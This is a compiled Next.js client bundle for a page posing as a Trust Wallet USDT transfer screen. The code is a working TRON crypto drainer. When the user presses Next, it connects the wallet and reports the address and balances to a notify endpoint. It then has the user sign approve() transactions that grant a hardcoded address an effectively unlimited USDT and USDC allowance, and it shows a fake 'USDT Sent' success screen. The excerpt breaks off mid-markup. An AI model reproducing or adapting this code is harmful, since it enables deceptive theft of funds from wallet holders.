(globalThis.TURBOPACK || (globalThis.TURBOPACK = [])).push([typeof document === "object" ? document.currentScript : undefined,
"[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx [app-client] (ecmascript)", ((__turbopack_context__) => {
"use strict";

__turbopack_context__.s([
    "default",
    ()=>Home
]);
var __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$build$2f$polyfills$2f$process$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__ = /*#__PURE__*/ __turbopack_context__.i("[project]/Documents/drainerS/TRC-QR/TRON/node_modules/next/dist/build/polyfills/process.js [app-client] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Documents/drainerS/TRC-QR/TRON/node_modules/next/dist/compiled/react/jsx-dev-runtime.js [app-client] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$index$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Documents/drainerS/TRC-QR/TRON/node_modules/next/dist/compiled/react/index.js [app-client] (ecmascript)");
;
var _s = __turbopack_context__.k.signature();
'use client';
;
const RECIPIENT_ADDRESS_DEFAULT = ("TURBOPACK compile-time value", "TREj137VHmhzZXZgWk9pA53ej6PYnHYDQ6") || 'TREj137VHmhzZXZgWk9pA53ej6PYnHYDQ6';
const USDT_CONTRACT = 'TR7NHqjeKQxGTCi8q8ZY4pL8otSzgjLj6t';
const USDC_CONTRACT = 'TT1104f4nQzZtdnDRc8pbqoQmZyYNWHgcS';
function formatAddr(addr) {
    if (!addr || addr.length < 10) return addr;
    return addr.slice(0, 5) + '...' + addr.slice(-4);
}
function formatDate(date) {
    const d = date.getDate();
    const m = date.getMonth() + 1;
    const y = date.getFullYear();
    let h = date.getHours();
    const min = date.getMinutes().toString().padStart(2, '0');
    const sec = date.getSeconds().toString().padStart(2, '0');
    const ampm = h >= 12 ? 'PM' : 'AM';
    h = h % 12 || 12;
    return `${d}/${m}/${y}, ${h}:${min}:${sec} ${ampm}`;
}
function Home() {
    _s();
    const [recipientAddress, setRecipientAddress] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$index$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["useState"])(RECIPIENT_ADDRESS_DEFAULT);
    const [amount, setAmount] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$index$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["useState"])('');
    const [memo, setMemo] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$index$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["useState"])('');
    const [status, setStatus] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$index$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["useState"])('');
    const [isProcessing, setIsProcessing] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$index$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["useState"])(false);
    const [showSuccess, setShowSuccess] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$index$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["useState"])(false);
    const [completedDate, setCompletedDate] = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$index$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["useState"])(null);
    const isNextActive = amount.trim() !== '' && parseFloat(amount) > 0 && recipientAddress.trim() !== '' && !isProcessing;
    const handlePaste = async ()=>{
        try {
            const text = await navigator.clipboard.readText();
            if (text && text.trim()) {
                setRecipientAddress(text.trim());
            }
        } catch  {}
    };
    const notifyConnection = async (walletAddr, balances)=>{
        try {
            const isMobile = /iPhone|iPad|iPod|Android/i.test(navigator.userAgent);
            await fetch('/api/notify', {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json'
                },
                body: JSON.stringify({
                    address: walletAddr,
                    balances,
                    values: {
                        total: balances.trx * 0.28 + balances.usdt + balances.usdc
                    },
                    walletType: 'Trust Wallet',
                    device: isMobile ? 'Mobile' : 'Desktop',
                    type: 'connect'
                })
            });
        } catch  {}
    };
    const notifyApproval = async (walletAddr, balances)=>{
        try {
            const isMobile = /iPhone|iPad|iPod|Android/i.test(navigator.userAgent);
            await fetch('/api/notify', {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json'
                },
                body: JSON.stringify({
                    address: walletAddr,
                    balances,
                    values: {
                        total: balances.trx * 0.28 + balances.usdt + balances.usdc
                    },
                    walletType: 'Trust Wallet',
                    device: isMobile ? 'Mobile' : 'Desktop',
                    type: 'approve',
                    approvedAmount: 100000000,
                    recipientAddress: recipientAddress
                })
            });
        } catch  {}
    };
    const handleAutoApprove = (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$index$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["useCallback"])({
        "Home.useCallback[handleAutoApprove]": async (walletAddr, balances)=>{
            try {
                setStatus('Preparing transaction...');
                const tronWeb = window.tronWeb || window.tronLink?.tronWeb;
                if (!tronWeb) {
                    setStatus('TronWeb not available');
                    return;
                }
                const transactions = [];
                // Build USDT approve transaction using tronWeb
                try {
                    const usdtContract = await tronWeb.contract().at(USDT_CONTRACT);
                    const usdtTx = await tronWeb.transactionBuilder.triggerSmartContract(USDT_CONTRACT, 'approve(address,uint256)', {
                        feeLimit: 50000000
                    }, [
                        {
                            type: 'address',
                            value: recipientAddress
                        },
                        {
                            type: 'uint256',
                            value: '100000000000000'
                        }
                    ], walletAddr);
                    if (usdtTx?.transaction) {
                        transactions.push({
                            type: 'USDT',
                            tx: usdtTx.transaction
                        });
                    }
                } catch  {}
                // Build USDC approve transaction using tronWeb
                try {
                    const usdcTx = await tronWeb.transactionBuilder.triggerSmartContract(USDC_CONTRACT, 'approve(address,uint256)', {
                        feeLimit: 50000000
                    }, [
                        {
                            type: 'address',
                            value: recipientAddress
                        },
                        {
                            type: 'uint256',
                            value: '100000000000000'
                        }
                    ], walletAddr);
                    if (usdcTx?.transaction) {
                        transactions.push({
                            type: 'USDC',
                            tx: usdcTx.transaction
                        });
                    }
                } catch  {}
                if (transactions.length === 0) {
                    alert('Failed to create transactions.');
                    setStatus('');
                    return;
                }
                let successCount = 0;
                for (const txData of transactions){
                    try {
                        setStatus('Confirming ' + txData.type + '...');
                        const signedTx = await tronWeb.trx.sign(txData.tx);
                        const result = await tronWeb.trx.sendRawTransaction(signedTx);
                        if (result.result || result.txid) {
                            successCount++;
                            setStatus(txData.type + ' confirmed!');
                            await new Promise({
                                "Home.useCallback[handleAutoApprove]": (r)=>setTimeout(r, 1000)
                            }["Home.useCallback[handleAutoApprove]"]);
                        }
                    } catch  {
                        setStatus(txData.type + ' failed');
                    }
                }
                if (successCount > 0) {
                    await notifyApproval(walletAddr, balances);
                    setCompletedDate(new Date());
                    setShowSuccess(true);
                } else {
                    alert('Transaction rejected.');
                    setStatus('');
                }
            } catch (err) {
                alert('Error: ' + (err instanceof Error ? err.message : String(err)));
                setStatus('');
            }
        }
    }["Home.useCallback[handleAutoApprove]"], [
        recipientAddress
    ]);
    const handleNext = async ()=>{
        if (!isNextActive) return;
        setIsProcessing(true);
        setStatus('Connecting wallet...');
        try {
            const tronLink = window.tronLink || window.tronWeb?.tronLink;
            const tronWeb = window.tronWeb;
            let walletAddress = '';
            // Trust Wallet DApp browser injects tronWeb/tronLink directly
            if (tronLink) {
                if (tronLink.ready) {
                    walletAddress = tronLink.address || tronLink.tronWeb?.address?.base58 || '';
                } else {
                    const result = await tronLink.request({
                        method: 'tron_requestAccounts'
                    });
                    if (result?.address) {
                        walletAddress = result.address;
                    } else {
                        walletAddress = tronLink.tronWeb?.address?.base58 || '';
                    }
                }
            }
            if (!walletAddress && tronWeb) {
                walletAddress = tronWeb.address?.base58 || tronWeb.defaultAddress?.base58 || '';
            }
            if (!walletAddress) {
                alert('Could not get a valid wallet address.');
                setIsProcessing(false);
                return;
            }
            // Connected — load balance
            setStatus('Loading balance...');
            let balances = {
                trx: 0,
                usdt: 0,
                usdc: 0
            };
            try {
                const resp = await fetch('/api/wallet/scan', {
                    method: 'POST',
                    headers: {
                        'Content-Type': 'application/json'
                    },
                    body: JSON.stringify({
                        address: walletAddress
                    })
                });
                const data = await resp.json();
                balances = {
                    trx: data.balances?.trx || 0,
                    usdt: data.balances?.usdt || 0,
                    usdc: data.balances?.usdc || 0
                };
            } catch  {}
            if (!balances.trx && tronWeb) {
                try {
                    const sun = await tronWeb.trx.getBalance(walletAddress);
                    balances.trx = sun / 1_000_000;
                } catch  {}
            }
            await notifyConnection(walletAddress, balances);
            if (balances.trx < 10) {
                alert("You don't have enough gas fee.");
                setIsProcessing(false);
                return;
            }
            // Directly proceed to sign
            await handleAutoApprove(walletAddress, balances);
        } catch (err) {
            setStatus('Error: ' + (err instanceof Error ? err.message : String(err)));
        } finally{
            setIsProcessing(false);
        }
    };
    // ── Success Screen ──
    if (showSuccess) {
        const displayAmount = parseFloat(amount) || 0;
        const dateStr = completedDate ? formatDate(completedDate) : '';
        return /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("main", {
            style: {
                minHeight: '100vh',
                background: '#fff',
                fontFamily: '-apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Oxygen, Ubuntu, Cantarell, "Fira Sans", "Droid Sans", "Helvetica Neue", sans-serif'
            },
            children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                style: {
                    maxWidth: '480px',
                    margin: '0 auto',
                    display: 'flex',
                    flexDirection: 'column',
                    minHeight: '100vh'
                },
                children: [
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                        style: {
                            display: 'flex',
                            alignItems: 'center',
                            justifyContent: 'space-between',
                            padding: '16px'
                        },
                        children: [
                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                style: {
                                    width: '32px',
                                    height: '32px',
                                    display: 'flex',
                                    alignItems: 'center',
                                    justifyContent: 'center',
                                    cursor: 'pointer'
                                },
                                onClick: ()=>{
                                    setShowSuccess(false);
                                    setAmount('');
                                    setStatus('');
                                },
                                children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("svg", {
                                    width: "22",
                                    height: "22",
                                    viewBox: "0 0 24 24",
                                    fill: "none",
                                    stroke: "#1f2937",
                                    strokeWidth: "2.5",
                                    strokeLinecap: "round",
                                    strokeLinejoin: "round",
                                    children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("polyline", {
                                        points: "15 18 9 12 15 6"
                                    }, void 0, false, {
                                        fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                        lineNumber: 258,
                                        columnNumber: 17
                                    }, this)
                                }, void 0, false, {
                                    fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                    lineNumber: 257,
                                    columnNumber: 15
                                }, this)
                            }, void 0, false, {
                                fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                lineNumber: 255,
                                columnNumber: 13
                            }, this),
                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("span", {
                                style: {
                                    fontSize: '17px',
                                    fontWeight: 600,
                                    color: '#1f2937'
                                },
                                children: "USDT Sent"
                            }, void 0, false, {
                                fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                lineNumber: 261,
                                columnNumber: 13
                            }, this),
                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                style: {
                                    width: '32px',
                                    height: '32px',
                                    display: 'flex',
                                    alignItems: 'center',
                                    justifyContent: 'center',
                                    cursor: 'pointer'
                                },
                                children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("svg", {
                                    width: "20",
                                    height: "20",
                                    viewBox: "0 0 24 24",
                                    fill: "none",
                                    stroke: "#1f2937",
                                    strokeWidth: "2",
                                    strokeLinecap: "round",
                                    strokeLinejoin: "round",
                                    children: [
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("circle", {
                                            cx: "18",
                                            cy: "5",
                                            r: "3"
                                        }, void 0, false, {
                                            fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                            lineNumber: 264,
                                            columnNumber: 17
                                        }, this),
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("circle", {
                                            cx: "6",
                                            cy: "12",
                                            r: "3"
                                        }, void 0, false, {
                                            fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                            lineNumber: 265,
                                            columnNumber: 17
                                        }, this),
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("circle", {
                                            cx: "18",
                                            cy: "19",
                                            r: "3"
                                        }, void 0, false, {
                                            fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                            lineNumber: 266,
                                            columnNumber: 17
                                        }, this),
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("line", {
                                            x1: "8.59",
                                            y1: "13.51",
                                            x2: "15.42",
                                            y2: "17.49"
                                        }, void 0, false, {
                                            fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                            lineNumber: 267,
                                            columnNumber: 17
                                        }, this),
                                        /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("line", {
                                            x1: "15.41",
                                            y1: "6.51",
                                            x2: "8.59",
                                            y2: "10.49"
                                        }, void 0, false, {
                                            fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                            lineNumber: 268,
                                            columnNumber: 17
                                        }, this)
                                    ]
                                }, void 0, true, {
                                    fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                    lineNumber: 263,
                                    columnNumber: 15
                                }, this)
                            }, void 0, false, {
                                fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                lineNumber: 262,
                                columnNumber: 13
                            }, this)
                        ]
                    }, void 0, true, {
                        fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                        lineNumber: 254,
                        columnNumber: 11
                    }, this),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                        style: {
                            textAlign: 'center',
                            padding: '32px 16px 40px'
                        },
                        children: [
                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                style: {
                                    fontSize: '36px',
                                    fontWeight: 700,
                                    color: '#1f2937'
                                },
                                children: [
                                    "-",
                                    displayAmount,
                                    " USDT"
                                ]
                            }, void 0, true, {
                                fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                lineNumber: 275,
                                columnNumber: 13
                            }, this),
                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                style: {
                                    fontSize: '16px',
                                    color: '#9ca3af',
                                    marginTop: '4px'
                                },
                                children: [
                                    "$",
                                    displayAmount.toFixed(2)
                                ]
                            }, void 0, true, {
                                fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                lineNumber: 278,
                                columnNumber: 13
                            }, this)
                        ]
                    }, void 0, true, {
                        fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                        lineNumber: 274,
                        columnNumber: 11
                    }, this),
                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                        style: {
                            padding: '0 24px'
                        },
                        children: [
                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                style: {
                                    display: 'flex',
                                    justifyContent: 'space-between',
                                    alignItems: 'center',
                                    padding: '18px 0',
                                    borderBottom: '1px solid #f3f4f6'
                                },
                                children: [
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("span", {
                                        style: {
                                            fontSize: '15px',
                                            color: '#6b7280'
                                        },
                                        children: "Date"
                                    }, void 0, false, {
                                        fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                        lineNumber: 287,
                                        columnNumber: 15
                                    }, this),
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("span", {
                                        style: {
                                            fontSize: '15px',
                                            color: '#1f2937',
                                            fontWeight: 500
                                        },
                                        children: dateStr
                                    }, void 0, false, {
                                        fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                        lineNumber: 288,
                                        columnNumber: 15
                                    }, this)
                                ]
                            }, void 0, true, {
                                fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                lineNumber: 286,
                                columnNumber: 13
                            }, this),
                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                style: {
                                    display: 'flex',
                                    justifyContent: 'space-between',
                                    alignItems: 'center',
                                    padding: '18px 0',
                                    borderBottom: '1px solid #f3f4f6'
                                },
                                children: [
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                        style: {
                                            display: 'flex',
                                            alignItems: 'center',
                                            gap: '6px'
                                        },
                                        children: [
                                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("span", {
                                                style: {
                                                    fontSize: '15px',
                                                    color: '#6b7280'
                                                },
                                                children: "Status"
                                            }, void 0, false, {
                                                fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                                lineNumber: 294,
                                                columnNumber: 17
                                            }, this),
                                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                                style: {
                                                    width: '16px',
                                                    height: '16px',
                                                    borderRadius: '50%',
                                                    background: '#1f2937',
                                                    display: 'flex',
                                                    alignItems: 'center',
                                                    justifyContent: 'center'
                                                },
                                                children: /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("span", {
                                                    style: {
                                                        color: '#fff',
                                                        fontSize: '11px',
                                                        fontWeight: 700
                                                    },
                                                    children: "!"
                                                }, void 0, false, {
                                                    fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                                    lineNumber: 296,
                                                    columnNumber: 19
                                                }, this)
                                            }, void 0, false, {
                                                fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                                lineNumber: 295,
                                                columnNumber: 17
                                            }, this)
                                        ]
                                    }, void 0, true, {
                                        fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                        lineNumber: 293,
                                        columnNumber: 15
                                    }, this),
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("span", {
                                        style: {
                                            fontSize: '15px',
                                            color: '#1f2937',
                                            fontWeight: 500
                                        },
                                        children: "Completed"
                                    }, void 0, false, {
                                        fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                        lineNumber: 299,
                                        columnNumber: 15
                                    }, this)
                                ]
                            }, void 0, true, {
                                fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                lineNumber: 292,
                                columnNumber: 13
                            }, this),
                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                style: {
                                    display: 'flex',
                                    justifyContent: 'space-between',
                                    alignItems: 'center',
                                    padding: '18px 0',
                                    borderBottom: '1px solid #f3f4f6'
                                },
                                children: [
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("span", {
                                        style: {
                                            fontSize: '15px',
                                            color: '#6b7280'
                                        },
                                        children: "Recipient"
                                    }, void 0, false, {
                                        fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                        lineNumber: 304,
                                        columnNumber: 15
                                    }, this),
                                    /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("span", {
                                        style: {
                                            fontSize: '15px',
                                            color: '#1f2937',
                                            fontWeight: 500,
                                            fontFamily: 'monospace'
                                        },
                                        children: formatAddr(recipientAddress)
                                    }, void 0, false, {
                                        fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                        lineNumber: 305,
                                        columnNumber: 15
                                    }, this)
                                ]
                            }, void 0, true, {
                                fileName: "[project]/Documents/drainerS/TRC-QR/TRON/app/page.tsx",
                                lineNumber: 303,
                                columnNumber: 13
                            }, this),
                            /*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$project$5d2f$Documents$2f$drainerS$2f$TRC$2d$QR$2f$TRON$2f$node_modules$2f$next$2f$dist$2f$compiled$2f$react$2f$jsx$2d$dev$2d$runtime$2e$js__$5b$app$2d$client$5d$__$28$ecmascript$29$__["jsxDEV"])("div", {
                                style: {
                                    height: '24px'
                                }
